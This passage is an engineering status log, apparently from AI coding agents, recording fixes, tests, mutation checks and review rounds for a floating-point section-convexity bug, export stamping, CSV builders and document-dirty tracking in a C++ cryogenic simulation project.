- Values at the first failure (aarch64 `long double`, IEEE quad, `\epsilon_{ld} = 1.93\times10^{-34}`): section coordinate 0.0020234375956533768, loop of 8 points, failing triple at index 5, turn `-2.35\times10^{-41}`, tolerance `2.32\times10^{-72}`. Points 5 and 6 share one `u`; point 7 differs by one quad ulp (`2^{-120}`). Real corners have turns near `6\times10^{-8}`.
- Why Windows passes: its `long double` is 80-bit x87. Rebuilding the unmodified file with the type aliased three ways gave: IEEE quad fails, emulated x87 (Boost `cpp_bin_float<64>`) passes, `double` fails. All three produce the 1-ulp artefacts (30, 10 and 40 of 6752 sections); on 80-bit all ten happen to lean convex. The Windows pass is luck, not correctness.
- Ruled out: libm `sin` and `cos` (every vertex sits at least `1.9\times10^{7}` double ulps from a float rounding boundary), sort order, uninitialised data, and GCC 13 against 16.
- Verified fix, in scratch copies only: orienting each crossed edge by its axial coordinate, id as tie-break, makes the whole test pass under quad, emulated x87 and `double`, with no tiny non-zero turn left. Not yet run on the Windows machine. No test exercises the nonconvex refusal with a truly concave section.
- Related and not investigated: `adaptive_geometry.cpp` also scales tolerances by `\epsilon_{ld}`, which is about `10^{15}` tighter here than on x87. This is platform step P2.
- The other Adaptive tests are sound regression gates here: `ctest -R adaptive` passes 12 of 13, and box-cavity sections have exact wall coordinates.

### P1 — curved-section crossing orientation (2026-11-17, branch `agent/e17/p1-crossing-orientation`, pull request opened by the orchestrator)

Change, all in `native/libs/plate/src/adaptive_channels.cpp`, `sectionAt` in `curvedCenterline`:

1. Each crossed triangle edge is oriented from its lower axial end, with the vertex id as the tie-break, instead of by id alone. The crossing is interpolated from endpoint `a`, so the rung and diagonal crossings of one ruled wall quad evaluate the same expression on the same operands and are bit-identical in any `long double` format. The orientation depends only on the unordered vertex pair, so the `crossing` map key stays unique per edge. Nothing else reads `a` and `b` after the swap except `xa`, `xb`, the fraction (now always in `(0,1)`) and the interpolation.
2. The turn test's tolerance gains a point-error term. The old tolerance `512\,\epsilon\,(|\Delta_{ab,0}\Delta_{bc,1}| + |\Delta_{ab,1}\Delta_{bc,0}|)` covers rounding inside the turn only. Each crossing coordinate `p = p_a + f\,(p_b - p_a)` takes six roundings, so `|\hat p - p| \leq \epsilon\,(|p| + 5|f(p_b - p_a)|) \leq 11\,\epsilon\,S` to first order, where `S` is the largest `|u|` or `|v|` over the endpoints of the section's crossed edges. Moving `a`, `b` and `c` by at most `\delta` per coordinate moves the exact turn by at most `2\delta\,(\lVert b-a\rVert_1 + \lVert c-b\rVert_1) + 8\delta^2`. The added term is `64\,\epsilon\,S\,(\lVert b-a\rVert_1 + \lVert c-b\rVert_1)`, about three times the first-order bound of `22\,\epsilon\,S\,(\ldots)`. It only decides whether a turn counts; areas, centroids and every published value are unchanged by it.

Why the second change. Orientation cannot make crossings bit-collinear on a wall that is exactly planar but tilted, because its crossings come from edges with different endpoints. A diamond-section duct with walls at 45° (vertices exact in float, so every wall is exactly planar) was refused as nonconvex under binary128, emulated x87 and `double` with the orientation fix alone. The largest artefact turn measured over the 7 diamond ducts that prepare, out of 60 variants tried, was `0.48\,\epsilon\,S\,(\ldots)` in binary128 and `0.47` in `double`, so the constant 64 leaves a margin above 100 against measured artefacts. A real reflex corner keeps a margin of at least `10^{12}`: L-section ducts with 1 mm and 1.5 mm arms (the test uses 1.5 mm) are refused at turns of `2.5\times10^{-7}` and `5.6\times10^{-7}\ \mathrm{m^2}`, at least `1.8\times10^{30}` times `roundoff + pointError` in binary128, `3.3\times10^{15}` in emulated x87 and `1.6\times10^{12}` in `double`.

Mechanism, re-checked before the change with an instrumented copy built outside the repo (scratch harness: the unmodified file compiled against the worktree's build tree and linked into the test): `ctest -R 'plate::adaptive_channels'` fails with "Curved channel section is nonconvex; branch/pocket topology is unqualified." on all seven curved-duct mappings (the default one and the six refinement and offset levels), which also fails the two dependent refinement checks per offset. At the first failure, coordinate 0.0020234375956533768, loop of 8 points, triple at index 5, turn `-2.35\times10^{-41}` against a tolerance of `2.32\times10^{-72}`. Points `a` and `b` have `u = 0.00700896935467548393560301047818490631` and point `c` has `u = 0.00700896935467548393560301047818490556`, one binary128 ulp lower. All three come from edges whose endpoints are the same two coordinates `(x,y) = (0.00200000009, 0.00700000022)` and `(0.00350000011, 0.00757402508)`; `a` (edge 14-15) and `b` (edge 11-15) were interpolated from the high-`x` end and `c` (edge 8-11) from the low-`x` end. The diagnosis holds.

Tests added to `native/libs/plate/tests/adaptive_channels_test.cpp`, existing cases unedited:

- Three convex swept ducts through the public interface (`prepareAdaptivePlate`, `prepareAdaptiveChannels`): ruled square sections with 16 rings at sine amplitude 0.0015 and 0.002, and the tilted planar diamond. Each must be accepted, and every interior centreline point (a section centroid) must lie within `10^{-12}` m of the linear interpolation of the ring centres, which is the section centroid for these centrally symmetric rings. Measured worst error: `1.7\times10^{-18}` m.
- A concave L-section duct, straight and curved: the plate prepares, and the mapping is refused with `UnsupportedTopology` and exactly the nonconvex message. This answers the diagnosis's open point: a dent made by moving vertices, notches and chevrons were refused earlier by `prepareAdaptivePlate` ("Disconnected surface sheets", "Signed winding is not a single oriented solid", ambiguous normals), but an L-shaped ring whose reflex vertex leads the cap fan prepares at 1 mm, 0.5 mm and 0.25 mm minimum cells.

Mutation checks, each the new test file built against a scratch copy of the source in three `long double` formats (native binary128, `double` by aliasing the type inside `sectionAt`, x87 by aliasing it to Boost `cpp_bin_float<64>` with x87's exponent range):

| Source variant | binary128 | `double` | x87 (emulated) |
| --- | --- | --- | --- |
| original (id order, no point term) | fails: square 0.0015, diamond, the existing curved cases | fails: square 0.002, diamond, the existing curved cases | fails: both squares, diamond; existing curved cases pass |
| orientation only | fails: diamond | fails: diamond | fails: diamond |
| point term only (id order kept) | passes | passes | passes |
| both (this change) | passes | passes | passes |
| convexity test disabled | fails: both L-section cases | — | — |

Recorded, accepted: the orientation change is not separately observable through the public interface once the point term is in. An id-order artefact is a genuine rounding error inside the `11\,\epsilon\,S` bound, so the tolerance absorbs it, and the published values are bit-identical either way in binary128 and x87 for every repo fixture. The interface was not widened. The orientation stays because it makes the common ruled-wall case exact instead of relying on the tolerance.

Byte pins and the engine-version rule:

- Searched `native/tests` (fixtures and module fixtures), `native/apps/cryostudio/goldens`, `docs/design/e16-*.json`, `docs/design/e16-adaptive-cartesian-status.md` and every test that reaches the Adaptive channel path (`prepareAdaptiveChannels` or `solveAdaptiveChannels`, called from `adaptive_plate.cpp` and `coupled/src/adaptive_station.cpp`). Nothing pins an Adaptive channel result byte for byte. The `curved-cavity` workload behind the E16 hashes (`e16-cpu-workload-evidence.json`, `e16-gpu-performance-observations.json`, `scripts/native/qualify-e16.ps1`) resets `channels`, so it never runs `curvedCenterline`, and its input and result hashes cannot move.
- Bitwise comparison (every centreline coordinate, axial edge, bin area, bin wall area, exchange area, `L`, and a full single-phase solve's `T_{max}` and mixed exit enthalpy), original against this change: the curved duct at four resolutions and two offsets is identical in emulated x87, and the straight and parallel box cavities are identical in both binary128 and emulated x87. In binary128 the original refuses the curved ducts, so there is nothing to compare. Between formats, this change's curved centrelines differ in 24 coordinates by one `double` ulp from binary128 to x87, which is P2's subject, not P1's.
- No version constant was bumped. The repo's rule names `CYCLE_ENGINE_VERSION` and `E1_ENGINE_VERSION` with regeneration of the web goldens, and neither covers this path: the web engine has no Adaptive channel code, and `E1_ENGINE_VERSION` is stamped by the uniform channel path. The Adaptive path stamps `AdaptivePlateField::algorithmVersion` (`"adaptive-hmm-0.1.0"`, `native/libs/core/include/cryo/adaptive_field.hpp`). The x87 comparison says the repo's Windows results do not move, but for other curved CAD channels the orientation change can move a section point by one `long double` ulp and occasionally a published centreline value by one `double` ulp, and geometries that used to be refused are now accepted. Whether that warrants an `algorithmVersion` bump is for [F] or the owner, alongside the engine bumps another step is making.
- To re-record on the Windows machine: nothing is known to need it. Run the native battery there after P1 and P2 merge, as the kickoff already lists. If any Adaptive channel output turns out to be pinned on a path this search missed, that is what to re-record.

Gate commands and results:

- `ctest --test-dir native/build/dev-linux-gcc -R 'plate::adaptive_channels' --output-on-failure` before the change: `0% tests passed, 1 tests failed out of 1`. After: `1/1 Test #84: plate::adaptive_channels ......... Passed`, printing `ruled square, amplitude 0.0015: centreline points=258, worst centroid error=1.73472e-18 m`, `ruled square, amplitude 0.002: ... worst centroid error=0 m` and `planar diamond: ... worst centroid error=1.73472e-18 m`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane5 native`, first run: `99% tests passed, 1 tests failed out of 243`; `cryostudio::region_editor_model` failed on the run and on the serial re-run with "the scan found the header's constants (a wrong path would find none)". Cause, unrelated to P1: that test finds `plate_warning_codes.hpp` through `__FILE__`, and its object, built when the worktree was set up, came through ccache with the wrapper's `CCACHE_BASEDIR`, which rewrites the source path to `../../apps/cryostudio/tests/region_editor_model_test.cpp`. That path does not resolve from the test's working directory. The source was unchanged. After recompiling that one object without `CCACHE_BASEDIR` (the binary then embeds the absolute path), the test passes. Every worktree built through the wrapper can hit this; it is reported to the orchestrator.
- Same command, second run: `100% tests passed, 0 tests failed out of 243`, `native ctest gate PASSED`, `plate::adaptive_channels ... Passed 1.71 sec`. Third run, on the committed source after a comment-only edit: `100% tests passed, 0 tests failed out of 243`, `plate::adaptive_channels ... Passed 1.74 sec`, `native ctest gate PASSED`. The 29 disabled `spirv_current` tests are not counted, as at baseline.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane5`: `[763/763] Linking CXX executable apps/cryoparity/cryoparity.exe`, `wincross compile check PASSED`; re-run on the committed source, `[146/146]` incremental steps, `wincross compile check PASSED`. Compile and link only; nothing executed.
- `gates:web`: not run. No file under `src/`, `validation/`, `scripts/` or the package files changed.

Not executed here: the battery on the Windows machine (x87 is emulated only in `sectionAt`, while `prepareAdaptivePlate`'s own `long double` tolerances in `adaptive_geometry.cpp` still run in binary128 here, so whether the three new swept ducts and the L-section duct prepare on Windows is unchecked; that is P2's territory).

### 1C.1 — Stamp plumbing (2026-11-17, branch `agent/e17/1c.1-stamp-plumbing`, PR opened by the orchestrator)

Built on `agent/e17-e18-integration` at `1b864f5` in worktree `/home/jiachengliu/cryo-wt/lane3`, preset `dev-linux-gcc`.

The brief's three checks, run before building on them:

- ResultProvenance member count. A brace-initialization probe (`T{AnyInit...}` with `template<class T> operator T&() const&&`) gives 8 with GCC 13.3 aarch64 and with mingw-w64 GCC 13 (`-fsyntax-only`), and 4 on a control struct of `int`, `std::string`, `std::optional<std::string>` and `std::vector<int>`. The pin is a `static_assert` in `export_stamp_test.cpp`. MSVC is not checked here.
- Headers. `cryostudio_export_stamp_test` links `cryo_app` and `cryo_plate`; `cryo_plate` links `cryo_cycle` PUBLIC, so `cryo/plate/channels/couple.hpp` (E1), `cryo/plate/channels/singlePhase/couple.hpp` (E7-SP native), `cryo/plate/transient.hpp` (E9), `cryo/plate/adaptive_plate_transient.hpp` (E16) and `cryo/cycle/constants.hpp` all compile in it. The target builds on both compilers.
- Token uniqueness. `startEngineJob` mints `{kind, nextGeneration}` and post-increments one counter shared by both job kinds. The counter lives in the one `AppState` the shell owns and nothing resets it (`grep nextGeneration` finds only `engine_coordinator.hpp`). So every token AppState admits is unique, across kinds as well. 2E's sweep tokens come from 2E; `admitWithFingerprint` refuses a token already pending.

Commands and the output relied on:

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache` printed `cryo: CRYO_GIT_SHA = 1b864f5ea35bc5d9d9d05def2627cfb03cf21b99` and `cryo: CRYO_APP_VERSION = dev`. In this git worktree `.git` is a file; `git -C native rev-parse HEAD` resolves through it to the branch head, as in a normal clone.
- `ctest --test-dir native/build/dev-linux-gcc -R 'cryostudio::(export_stamp|window_async_controller|plate_cli_json)' --output-on-failure`: 3 of 3 passed. The export_stamp binary prints `build identity: Cryo Studio dev (1b864f5ea35b) (commit 1b864f5ea35bc5d9d9d05def2627cfb03cf21b99)`.
- The ledger cases were checked against two deliberate faults in a scratch build (binding disabled; oldest-first eviction ignoring expired owners). Each made `cryostudio::window_async_controller` fail. The source was restored before the gates.
- Byte identity of the dumps: a scratch program dumped `canonicalPlateInputJson` and `canonicalPlateLoopSpecJson` (the sample plate plus a source component) once with `plate_cli_json.cpp` from `1b864f5` and once with this step's file. Output: `cmp` equal, SHA-256 `6c680b469ca295a3b71c3306d2013007e503e988da1bd250a88e61ced87b07b1` for both (41670 bytes). `cryostudio::workshop_e2e` byte-compares the Workshop hash pins against the committed fixture and passes.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane3 native`: `native build OK`, `99% tests passed, 1 tests failed out of 244`, `baseline exception still failing (expected on this platform): plate::adaptive_channels`, `native ctest gate PASSED`. In that run `cryostudio::export_stamp`, `cryostudio::window_async_controller`, `cryostudio::plate_cli_json`, `cryostudio::workshop_e2e`, every `cryostudio::plate_e2e_*`, `cryostudio::legacy_plate_cli`, `cryostudio::transient_cli` and `cryostudio::transient_golden` passed.
- The first gate run also failed `cryostudio::region_editor_model` ("the scan found the header's constants"). That test finds its header from `__FILE__`. Its object in this worktree was built at 05:10, before this step began, through ccache with `CCACHE_BASEDIR` set, which makes `__FILE__` relative. Recompiling that one object with `CCACHE_DISABLE=1` gave an absolute `__FILE__`, and the test passed in the second gate run above. No source changed. Any worktree whose object comes from a `CCACHE_BASEDIR` compile can hit the same failure.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane3`: `wincross compile check PASSED`. The log shows `build_info.cpp`, `export_stamp.cpp`, `submission_fingerprint.cpp` and both test targets compiled.
- `npm run gates:web`: not run. No file under `src/`, `validation/`, `scripts/` (other than `release.ps1`) or the package files changed.

Recorded, accepted (differences from the spec text, none changing the design):

- The two definitions are a source property of `build_info.cpp` (`set_source_files_properties`), not `target_compile_definitions` on `cryostudio`. They reach `build_info.cpp` in `cryostudio` and in the export_stamp test target, and a new commit recompiles one file instead of the whole app.
- The fingerprint string is `fnv1a64:<16 hex>`, the exact `input_hash` value in the draft `docs/export-formats.md`.
- `engineStamp(PlateLoopResult)` returns the loop's own `engineVersion`. A second overload, `engineStamp(loop, station)`, returns `plate-loop=<v>;<station stamp>`, the draft's rule for a loop run's plate tables.
- `stampLines(stamp, tableId)` takes the table id, so its pairs are the draft's whole stamp block in order. `buildIdentityStamp()` and `meshDescriptor()` are the names chosen for the build-identity fill and the mesh descriptors, which the spec leaves unnamed.
- The ledger kind is `RunLedgerKind {Cycle, Plate, PlateLoop}`. Pending entries are `RunLedgerEntry {token, kind, fingerprint, sweep}`. `publishedFingerprint` takes `std::shared_ptr<const void>`, so a plate, loop or cycle owner all convert to it.
- A new admission also replaces a pending entry with the same token. It does not drop an older same-kind entry whose completion the running `advance()` call is consuming, so that entry stays readable until the call ends.

Not executed here: `scripts/native/release.ps1` (Windows only, consequence 2). Its edit passes `-DCRYO_APP_VERSION=$Version` to both `cmake --preset` calls, and is unrun until the owner's release lane.

Review fixes (2026-11-17, after the approve verdict on `84e100c`):

- The kickoff checkbox for 1C.1 is back to `[ ]`. The brief's file list does not include `docs/PLAN-E17-kickoff.md`; the orchestrator ticks it at merge.
- `submissionFingerprint` serialises its envelope (and the coolant-fluid round trip) with `error_handler_t::replace`. That first fix did not cover plate-loop runs: `canonicalPlateLoopSpecJson` still re-parsed the secondary block (fluid, lines, pump, sink) through strict `dump()` calls. See the round-2 fixes below for the rest.
- `admitUserRun` no longer removes a sweep-owned entry with the same token. 2E must draw sweep tokens that AppState never mints; this stays open in the spec's Not verified list. The first fix used an `assert` for this; round 2 below replaced it.
- Recorded, accepted (review notes, no change): the mesh buffers are hashed without length framing, as the draft `docs/export-formats.md` step 1 specifies (a contract change for the spec owner before any `input_hash` is pinned); the six-entry published ledger is shared by cycle, plate and loop owners, as the spec's capacity rule says; the UI-thread fingerprint time on a 2-million-triangle import is not measured and is carried to gate γ.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane3 native`: `native build OK`, `99% tests passed, 1 tests failed out of 244`, `baseline exception still failing (expected on this platform): plate::adaptive_channels`, `native ctest gate PASSED`. `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane3`: `wincross compile check PASSED`.

Review fixes, round 2 (2026-11-17, after the approve verdict on `1b8892e`):

- `canonicalPlateLoopSpecJson` now re-parses the four secondary-block writers (fluid, lines, pump, sink) through `dump(-1, ' ', false, error_handler_t::replace)`. With this and the round-1 change, invalid UTF-8 in a coolant fluid's `name` or `label` no longer throws at admission, for plate and for plate-loop runs. For valid UTF-8 the bytes equal the strict `dump()`, so no `--dump` output changes. In the gate run below, `cryostudio::plate_cli_json`, `cryostudio::workshop_e2e` and every `cryostudio::plate_e2e_loop_secondary_*` passed unedited.
- `admitUserRun` no longer relies on an `assert`. That check was compiled out under `-DNDEBUG`, which `dev-linux-gcc` and `release.ps1` both use. Now, in every build type, a user admission whose token a sweep entry already holds still supersedes older same-kind user entries. It keeps the sweep entry and records no entry of its own. So the run binds nothing, its exports stamp `unavailable`, and `pending_` never holds two entries under one token. 2E's sweep tokens must still never come from AppState's counter (Not verified, as before).
- New tests. `export_stamp_test.cpp` `invalidUtf8Labels`: a `PlateRunRequest` coolant label and a `PlateLoopRunRequest` secondary-fluid label containing `\xff` both fingerprint without throwing, and a valid secondary label still changes the hash. `window_async_controller_test.cpp` `ledgerSweepTokenCollision`: a sweep entry holds the token AppState mints next. The user run is admitted and accepted, and the test checks four things. The sweep entry keeps the token. The user result binds nothing. The sweep entry survives `advance()`. After a single `releaseLedgerEntry`, no entry is left. With the two source files reverted to `1b8892e` in a scratch build, both tests fail: `FAIL: a PlateLoopRunRequest secondary fluid label with invalid UTF-8 does not throw` and `FAIL: ledger collision: the colliding user run binds nothing (its exports stamp unavailable)`. They pass with the fix, and the source was restored before the gates.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane3 native`: `native build OK`, `99% tests passed, 1 tests failed out of 244`, `baseline exception still failing (expected on this platform): plate::adaptive_channels`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261117-055809.log`). `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane3`: `wincross compile check PASSED`.

### 1C.2 — CSV builders (2026-11-17, branch `agent/e17/1c.2-csv-builders`, IN REVIEW)

Built in worktree `/home/jiachengliu/cryo-wt/lane3`, preset `dev-linux-gcc`. The first pass (brief steps 1 to 4) stopped at step 5 for want of rulings. The [F] rulings 18, 19 and 20 of 2026-11-17 then arrived with the merge of `agent/e17-e18-integration` (merge commit `35d6095`; the conflicts in the status table and in `libs/app/CMakeLists.txt` were resolved by keeping both sides). The finishing commit is `506a1a0`; the commit after it is docs-only (this entry).

What the step built:

- `native/libs/app/include/cryo/app/csv_format.hpp`, `src/csv_format.cpp`, `tests/csv_format_test.cpp`: `csvField`, `csvNumber`, `writeStampLines(lines, bom = true)`, and (ruling 20, accepted) `csvInt`, `csvBool`, `using CsvStampLines`. Dependency-free; comma only.
- `export_tables.{hpp,cpp}` (cryostudio): five builders, all `(result[, provenance], const ExportStamp&, bool bom = true)` returning bytes. `cycleStatePointsCsv(const cryo::SystemResult&, ...)`, `cycleSummaryCsv(const cryo::SystemResult&, ...)`, `plateSummaryCsv(const cryo::PlateSimResult&, ...)`, `plateChannelMarchCsv(const cryo::PlateSimResult&, ...)`, `plateSourcesCsv(const cryo::PlateSimResult&, const cryo::app::PlateResultPresentationProvenance*, ...)`. Table ids `kTableCycleStatePoints`, `kTableCycleSummary`, `kTablePlateSummary`, `kTablePlateChannelMarch`, `kTablePlateSources`, `kTableTransientMarch`. A builder never refuses: given an `ok = false` result it writes the stamp, the header and the rows the fields support; the callers gate on ok.
- Ruling 18, in `ui/platelab/results_panel_model.{hpp,cpp}` (namespace `cryostudio::ui`): `std::optional<cryo::ChannelPhase> effectiveChannelPhase(const cryo::ChannelResult&, const cryo::PlateChannelsResult&)`, `bool isSensiblePhase(const std::optional<cryo::ChannelPhase>&)`, `bool isSensibleChannel(const cryo::ChannelResult&, const cryo::PlateChannelsResult&)`. Per channel, falling back to the result's phase. `presentChannels` calls them for the exit column, dryout chip and tooltip; the existing `cryostudio::results_panel_model` test passes unedited. `plate_summary` writes `channels` and `channel<id>` rows and `plate_channel_march` writes quality through the same helper.
- Ruling 19: `std::string engineStamp(const cryo::plate::TransientResult&)` in `export_stamp.{hpp,cpp}`; the plate rule on the transient's own provenance (`NATIVE_ENGINE_VERSION` when absent) plus `;adaptive=` from `lastStep.adaptive`. New cases in `export_stamp_test.cpp` (uniform E9, adaptive E16, no provenance, lastStep ignored; components in `knownEngineVersions()`).
- `ui/transient/transient_results_model.{hpp,cpp}`: `std::vector<TransientCsvColumn> transientCsvColumns(const std::vector<TransientCsvSeriesK>& seriesK, const cryo::plate::TransientResult* result)` (degrees C, `_C` suffix, owning copies; pool and film columns in SI) and `std::string transientMarchCsv(const std::vector<double>& timeS, const std::vector<TransientCsvColumn>& columns, const cryo::app::CsvStampLines& stampLines)`; no CSV code of its own. The Export CSV tooltip says degrees C.
- `window_app.cpp` (the `controller.exportCsv` lambda body in `makeTransientController`, two includes, and the comment above the lambda): one `transientCsvColumns` call, the stamp (`buildIdentityStamp()`, `engineStamp(r)`, `inputsCurrent` = not the [QW-3] stale expression copied from `takeTransientLiveData`, `exportedUtc` from `gmtime_s` on `_WIN32` and `gmtime_r` elsewhere), and `stampLines(stamp, kTableTransientMarch)` passed to `transientMarchCsv`. Dialog, default name, binary write and error paths unchanged.
- CMake: `export_tables.cpp` in the cryostudio sources; `cryostudio::export_tables` (labels `cpu;app`); `app::csv_format`.

Commands and the output relied on (all on the committed tree `506a1a0`):

- `cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache` after the merge, then `ninja -C native/build/dev-linux-gcc -j 8`: the whole tree builds, including `cryostudio`.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane3 native`: `native build OK`, `100% tests passed, 0 tests failed out of 249`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261117-095545.log`). In it `app::csv_format`, `cryostudio::export_tables`, `cryostudio::transient_results_model`, `cryostudio::results_panel_model` and `cryostudio::export_stamp` pass; `plate::adaptive_channels` passes too (no baseline exception).
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane3`: `wincross compile check PASSED`. This compiled `export_tables.cpp`, `csv_format.cpp` and `window_app.cpp` with its `_WIN32` `gmtime_s` branch for Windows; nothing was executed.
- `gates:web`: not run; nothing under `src/`, `validation/`, `scripts/` or the package files changed.

Not verified here: the Excel list-separator check on a team PC (D-E17-5, the owner's); the `_WIN32` `gmtime_s` branch at runtime; the Export CSV button itself in a running window (no window was opened; the call site is compile-checked and its pieces are ctest-pinned).

Recorded: the draft `docs/specs/drafts/docs/export-formats.md` says `quality` follows `ChannelsResult.phase`; ruling 18 makes it per channel. The draft moves to `docs/export-formats.md` in a later step and should say "per channel" then.

Review round 1 (2026-11-17): approve; the four earlier blocking findings are fixed and the reviewer re-ran the native gate (249 of 249). Remaining items:

- Recorded, accepted: the message of merge commit `35d6095` ends with git's `# Conflicts:` lines instead of the Claude-Session line (it was made with `git commit --no-edit`). The reviewer's fix was to recreate the branch and re-merge. This round's rules forbid amending, rebasing or forcing, and the branch is unpushed but its history is shared with the review record, so the history is left as it is. The merge changes no file beyond the two conflict resolutions already described above. Every commit made after it ends with the Claude-Session line.
- Carried to the step that owns `window_app.cpp` next (1C.5 or 2E): the `inputs_current` expression in the `exportCsv` lambda copies the [QW-3] stale expression in `takeTransientLiveData`; it should become one helper, for example `transientRunStale(const ShellState&)`, used by both.
- Fixed in round 2 (commit `3bf0623`): `export_tables_test.cpp` now reads lines through a bounds-checked `at(lines, i)`, so a builder that returns too few lines prints FAIL instead of crashing the test. No check was changed or weakened.
- Carried to the move of the draft to `docs/export-formats.md`: `plate_summary` writes the `mixed_exit_T` row only when the engine set `mixedExitTemperature` (as the panel does); `quality` is per channel with a fallback to the result's phase (ruling 18); the transient `engine_version` follows ruling 19.

Review round 2 (2026-11-17): approve. The merge-commit message finding stays recorded as accepted (no history rewrite; the orchestrator may squash or give the pull request merge a message ending with the Claude-Session line). The reviewer's note about the carried size-check item is resolved inside this step (above). Gates re-run on the committed tree `3bf0623` (test file only changed): `native build OK`, `100% tests passed, 0 tests failed out of 249`, `native ctest gate PASSED` (log `.gate-logs/native-ctest-20261117-100703.log`); `wincross compile check PASSED`. `gates:web`: not run; nothing web-side changed. The last commit after `3bf0623` is this docs-only evidence edit.

### 1A.1 — Document key and newDesign in AppState (2026-11-17, branch `agent/e17/1a.1-document-key`, pull request opened by the orchestrator)

Built on `agent/e17-e18-integration`. Changed files: `native/libs/app/include/cryo/app/app_state.hpp`, `native/libs/app/src/app_state.cpp`, `native/libs/app/src/graph_io.hpp`, `native/libs/app/src/graph_io.cpp`, `native/libs/app/tests/document_revision_test.cpp` (new), `native/libs/app/CMakeLists.txt`, and the two E17 documents. No UI file, no web file, no existing test was edited, and `serializeDesign` output is unchanged (the existing save and round-trip tests pass unedited).

Commands and the lines relied on:

- `cd native && cmake --preset dev-linux-gcc -DCMAKE_C_COMPILER_LAUNCHER=ccache -DCMAKE_CXX_COMPILER_LAUNCHER=ccache` then `ninja -C build/dev-linux-gcc -j 8 app_document_revision_test`: builds with `-Wall -Wextra -Werror`.
- `ctest --test-dir native/build/dev-linux-gcc -R 'app::document_revision' --output-on-failure`: `1/1 Test #149: app::document_revision ... Passed`.
- Test sensitivity check (scratch edit, reverted): with `documentDirty()` forced to return false the test printed `FAIL: a move to P1 reads dirty`, `FAIL: the committed plate edit reads dirty` and a `FAIL: <family>: documentDirty() equals (serializeDesign() != baseline bytes)` line for every mutating family.
- `/home/jiachengliu/cryo-baseline/gates.sh /home/jiachengliu/cryo-wt/lane1 native`: `native build OK`, `99% tests passed, 1 tests failed out of 244`, `baseline exception still failing (expected on this platform): plate::adaptive_channels`, `native ctest gate PASSED`. `app::document_revision`, `app::app_state`, `app::geometry_document`, `app::graph_io`, `app::workshop_state`, `app::project_file_io` and the design round-trip tests passed with no edit.
- `/home/jiachengliu/cryo-baseline/wincross.sh /home/jiachengliu/cryo-wt/lane1`: `wincross compile check PASSED`.
- `npm run gates:web`: not run, no file under `src/`, `validation/`, `scripts/` or the package files changed.

Review round (2026-11-17, [F] rulings): (1) a freshly constructed `AppState` now reads clean, because the constructor ends with `markDocumentSaved()`; `documentKey()` reads only `nodes`, `edges`, `ambient`, `workshop` and `plate`, all initialised before the constructor body, needs no engine or props, and serializes a few hundred bytes for an empty design. Nothing else in the tree constructs an `AppState` and then reads `documentDirty()` (it has no caller outside `document_revision_test`), and the full battery passes. Test 1 now asserts fresh is clean, an edit is dirty, `markDocumentUnsaved` is dirty and `markDocumentSaved` is clean. (2) Test 3 now grows `nodeCounter_` before `beginRunPlate`, captures the revision just before `newDesign`, and carries a control (same state, no `newDesign`: the late `finishRunPlate` returns true). With the `newDesign` call commented out in a scratch build, test 3 failed on every post-`newDesign` check (late finish accepted, result published, serialization differs, revision not increased, node counter not reset). (3) `testGeometryAddressReuse` builds mesh A and mesh B by placement new at one address, releases every owner of A, imports B under the same name, asserts the address and the key strings are equal, and asserts `documentDirty()`. With the `expired()` check disabled in a scratch build it failed with `FAIL: a different mesh at a recycled address reads dirty`. Both scratch edits were reverted before the commit.

Recorded, accepted: the spec's tie, `documentDirty()` equals (`serializeDesign()` != the bytes at the last save), holds from a just-saved state for every mutation family, which is what test 2 proves. It does not hold in general. `serializeDesign` is const but patches the backing document in place, so a serialize between edits can normalise tokens: an integer `300` rewritten as a double, a deleted and re-added node moving to the tail of the node array, workshop junk dropped. The bytes then differ while the key is equal, and every such difference is non-semantic. Also `graphKey` spells non-finite numbers, so the key is stricter than the bytes there. [F] ruling: the document key defines "modified"; byte equality is the test oracle from a just-saved state only. The question is carried to the phase-1 adversarial review, and 1A.4 (autosave) is where it becomes reachable.

Gates after the review round, run on the committed tree (`bba1511`): `gates.sh ... native`: `native build OK`, `99% tests passed, 1 tests failed out of 244`, `baseline exception still failing (expected on this platform): plate::adaptive_channels`, `native ctest gate PASSED`; `wincross.sh`: `wincross compile check PASSED`; `gates:web` not run (no web file changed).

Review round 2 (2026-11-17): test 3's "no derived plate state survives" check was vacuous for `plate.bodies` and `plate.lastCompletedResult`. `makeInFlight` now imports a two-component mesh (so `plate.bodies` is non-empty) and completes one earlier plate run (so `plate.lastCompletedResult` is set), asserting both before the in-flight run begins. Scratch mutations, each reverted: removing `plate.bodies.clear()` from `newDesign` fails with `FAIL: no derived plate state of the old document survives`; removing `plate.lastCompletedResult.reset()` from `resetForDocumentReplace` fails with the same line. Gates after this round, on the committed tree (`c94195a`, test file only): `gates.sh ... native`: `native build OK`, `99% tests passed, 1 tests failed out of 244`, `baseline exception still failing (expected on this platform): plate::adaptive_channels`, `native ctest gate PASSED`; `wincross.sh`: `wincross compile check PASSED`; `gates:web` not run. Two review notes were left as they are: the `documentDirty` and `markDocumentSaved` header comments (a comment-only header change needs [F]'s agreement; the phase-1 adversarial review carries the key-versus-bytes question) and the non-finite string spelling in `graphKey` (cannot collide for any typed `PartData` field today; 1B should revisit if its key covers free-form strings).

